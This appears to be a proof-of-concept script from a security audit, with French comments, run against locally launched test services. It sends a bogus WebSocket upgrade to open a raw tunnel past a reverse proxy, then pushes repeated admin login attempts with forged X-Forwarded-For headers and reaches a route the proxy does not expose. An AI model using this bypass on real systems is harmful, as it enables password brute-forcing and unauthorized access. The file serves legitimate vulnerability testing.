// R400-Z1-2 : par le relais « entree », une demande WebSocket vers une route ordinaire ouvre un tuyau brut vers le
// service ; les requêtes suivantes y passent avec les en-têtes de l'attaquant, sans le relais.
//   node z1-2-relais-tuyau.mjs <dossier des services>
import { connect } from 'node:net';
import * as A from './aide.mjs';

const racine = process.argv[2];
const r = {};
try {
  // Le service des comptes permet trois essais de connexion par adresse.
  const P = await A.lancerServices(racine, ['comptes', 'catalogue', 'commandes'], { comptes: { HUMALIS_LIMITE_CONNEXION: '3', ERREURS_ADRESSE: 'https://127.0.0.1:9/e', ERREURS_CLE: 'c' } });
  const E = P.entree;
  const faux = { email: A.ADMIN, password: 'Faux-Mot-De-Passe-1!' };
  // Le témoin : par le chemin ordinaire, le quatrième essai est refusé, quelle que soit l'adresse d'origine écrite par le client.
  r.ordinaire = [];
  for (let i = 0; i < 6; i++) r.ordinaire.push((await A.requete(E.base, 'POST', '/auth/login', { 'x-forwarded-for': '9.9.9.' + i }, faux)).s);
  // L'attaque : une demande WebSocket vers une route qui n'en est pas un, puis huit essais dans le même tuyau.
  const corps = JSON.stringify(faux);
  const recu = await new Promise((fin) => {
    let texte = '';
    const s = connect(E.port, '127.0.0.1', async () => {
      s.write('GET /api/annonces HTTP/1.1\r\nHost: x\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n');
      await A.pause(500);
      for (let i = 0; i < 8; i++) {
        s.write('POST /auth/login HTTP/1.1\r\nHost: x\r\nX-Forwarded-For: 7.7.7.' + i + '\r\nContent-Type: application/json\r\nContent-Length: ' + corps.length + '\r\n\r\n' + corps);
        await A.pause(150);
      }
      // Une adresse que le relais ne sert pas (elle n'est pas dans sa table) : atteinte quand même, par le tuyau.
      s.write('GET /dashboard/summary HTTP/1.1\r\nHost: x\r\n\r\n');
      await A.pause(400);
      s.destroy();
      fin(texte);
    });
    s.on('data', (d) => (texte += d));
    s.on('error', () => fin(texte));
  });
  const statuts = [...recu.matchAll(/HTTP\/1\.1 (\d+)/g)].map((m) => Number(m[1]));
  r.premiereReponse = statuts[0];
  r.tuyau = statuts.slice(1, 9);
  r.adresseHorsTable = statuts[9] ?? null;
  r.parLeRelais = (await A.requete(E.base, 'GET', '/dashboard/summary')).s;
} catch (erreur) {
  r.erreur = String(erreur?.stack ?? erreur);
} finally {
  A.toutArreter();
}
console.log(JSON.stringify(r));
process.exit(r.erreur ? 1 : 0);
